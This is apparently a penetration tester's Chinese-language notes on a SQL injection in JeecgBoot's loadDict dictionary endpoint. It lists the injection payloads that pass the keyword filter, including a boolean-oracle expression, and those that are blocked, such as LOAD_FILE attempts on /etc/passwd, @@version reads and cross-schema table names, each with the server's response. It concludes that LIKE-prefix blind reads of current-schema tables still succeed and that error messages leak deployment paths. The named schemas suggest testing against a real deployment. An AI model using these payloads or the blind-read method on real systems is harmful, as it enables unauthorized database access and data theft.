# loadDict 过滤边界（负面情报）

接口: GET https://<HOST>/jeecgboot/sys/dict/loadDict/{dictCode}.js
dictCode = {table},{textCol},{valueCol},{condition}，第 4 段直拼 WHERE。
实测真实 SQL: `SELECT {text} AS "text", {value} AS "value" FROM {table} WHERE {condition}`（mapper: SysDictMapper.queryPageTableDictWithFilter）

## 能过
- `1=1&&(@a.js:=1)&&@a.js`（布尔 oracle，有行/无行差分）
- 括号、比较运算、裸列名、`&&`

## 不能过
| 载荷 | 返回 |
|---|---|
| `1=1 AND 1=1`（AND 关键字） | 操作失败：参数存在SQL注入风险 |
| `(SELECT 1)=1` / 任何 SELECT | 同上 |
| `@@version` / `@@secure_file_priv` | 同上 |
| `VERSION()` | 同上 |
| 表段 mysql.user / information_schema.tables | 同上 |
| `load_file(0x2F...)`、`LOAD_FILE (0x...)`、`LoAd_FiLe(CHAR(...))` | 操作失败：请注意，值可能存在SQL注入风险!---><小写值> |
| `LOAD_FILE('/etc/passwd')` | HTTP 200 code404 路径不存在（path variable 不能含 /，路由被切断） |
| 表段 `advert.sys_user` | 操作失败：表名不合法，存在SQL注入风险!--->advert.sys_user |
| 表段 `` `cesuan`.`users` `` | 操作失败：白名单校验未通过！ |

## 结论
- 无法调用 LOAD_FILE（大小写/空格/CHAR/HEX/注释 全试），无法读 @@ 变量，无法查 mysql.user → 文件读与 FILE/secure_file_priv 判型在本原语上不可行。
- 跨 schema 裸引用 / 反引号 / 子查询三路全堵；只能读当前 schema 纯标识符表名。
- 修正既有说法"第 4 段不做任何过滤"：实际有关键字过滤，只有条件形态（&&、()、比较）能过。
- 旁路价值：无 SELECT 谓词盲取（`1=1&&<col> LIKE 'pre%'`、`id>N`）仍可对当前 schema 表做布尔盲读；错误回显可泄露宿主部署路径与 mapper 类名。